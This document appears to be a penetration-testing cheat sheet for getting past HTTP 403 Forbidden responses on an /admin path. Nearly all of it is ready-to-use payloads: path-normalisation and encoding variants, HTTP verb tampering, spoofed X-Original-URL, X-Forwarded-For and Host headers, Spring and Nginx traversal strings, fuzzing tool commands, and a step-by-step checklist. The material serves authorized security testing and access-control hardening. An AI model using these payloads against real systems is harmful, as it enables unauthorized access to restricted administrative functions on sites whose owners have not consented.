# 🚫→✅ 403 Forbidden Bypass

## Overview

A 403 response means the server understood the request but refuses to authorize it. Bypass techniques exploit misconfigured access controls, reverse proxy rules, or header interpretation differences.

---

## Path Manipulation

```
# Original blocked path
GET /admin HTTP/1.1

# Try variations
/admin/
/admin//
//admin
/./admin
/admin/.
/%2fadmin
/ADMIN
/admin%20
/admin%09
/admin%00
/admin;
/admin..;/
/admin/..;/
/..;/admin
```

---

## HTTP Method Tampering (Verb Tampering)

```
GET /admin → 403
POST /admin → 200 ✅
PUT /admin → 200 ✅
HEAD /admin → 200 ✅
OPTIONS /admin → 200 ✅
TRACE /admin → 200 ✅
```

---

## Header-Based Bypasses

Some reverse proxies trust internal headers for routing:

```http
X-Original-URL: /admin
X-Rewrite-URL: /admin
X-Custom-IP-Authorization: 127.0.0.1
X-Forwarded-For: 127.0.0.1
X-Forwarded-Host: localhost
X-Remote-IP: 127.0.0.1
X-Remote-Addr: 127.0.0.1
X-Client-IP: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Host: localhost
X-Originating-IP: 127.0.0.1
True-Client-IP: 127.0.0.1
Forwarded: for=127.0.0.1
```

---

## Protocol Tricks

```
# Try HTTP/1.0 or HTTP/2
GET /admin HTTP/1.0
Host: target.com

# Connect via HTTPS vs HTTP
http://target.com/admin  →  https://target.com/admin
```

---

## URL Encoding Tricks

```
/admin → /%61dmin (URL encode 'a')
/admin → /admin%2f (trailing slash encoded)
/admin → /%2fadmin (leading slash encoded)

# Double encoding
%252fadmin → decodes twice to /admin

# Unicode normalization
/ādmin → /admin (Unicode 'ā' → 'a')
```

---

## Referrer / Host Header Manipulation

```http
Referer: http://target.com/admin
Host: localhost
Host: 127.0.0.1
Host: internal.target.com
```

---

## Bypassing via Different Extensions

```
/admin.json
/admin.html
/admin.php
/admin.asp
/admin.txt
```

---

## Path Normalization Tricks (Apache/Nginx)

```
# Nginx alias traversal
/static../admin

# Apache AllowOverride bypass
/admin/.htaccess

# Path traversal via semicolons (Spring, Java)
/admin;foo=bar
/admin/..;/
```

---

## IP-Based Restriction Bypass

If access is restricted to specific IP ranges:

```http
X-Forwarded-For: 192.168.1.1
X-Forwarded-For: 10.0.0.1
X-Forwarded-For: 172.16.0.1
X-Client-IP: 127.0.0.1
```

---

## Automation Tools

```bash
# 403fuzzer
python3 403fuzzer.py -u "http://target.com/admin"

# byp4xx (Bash script)
./byp4xx.sh http://target.com/admin

# Burp Suite Intruder
# Use payloads from PayloadsAllTheThings 403 bypass list
```

---

## Checklist

- [ ] Try all HTTP verbs
- [ ] Add `X-Forwarded-For: 127.0.0.1` header
- [ ] Try `X-Original-URL:` and `X-Rewrite-URL:` headers
- [ ] Add trailing slashes, double slashes
- [ ] URL encode the path components
- [ ] Try different protocol (http vs https)
- [ ] Add path after the blocked endpoint (e.g., `/admin/..`)
- [ ] Test with Burp Repeater and compare response lengths

---

## References

- [PayloadsAllTheThings - 403 Bypass](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/HTTP%20Bypass/HTTP-Bypass.md)
- [HackTricks - 403 & 401 Bypasses](https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/403-and-401-bypasses)
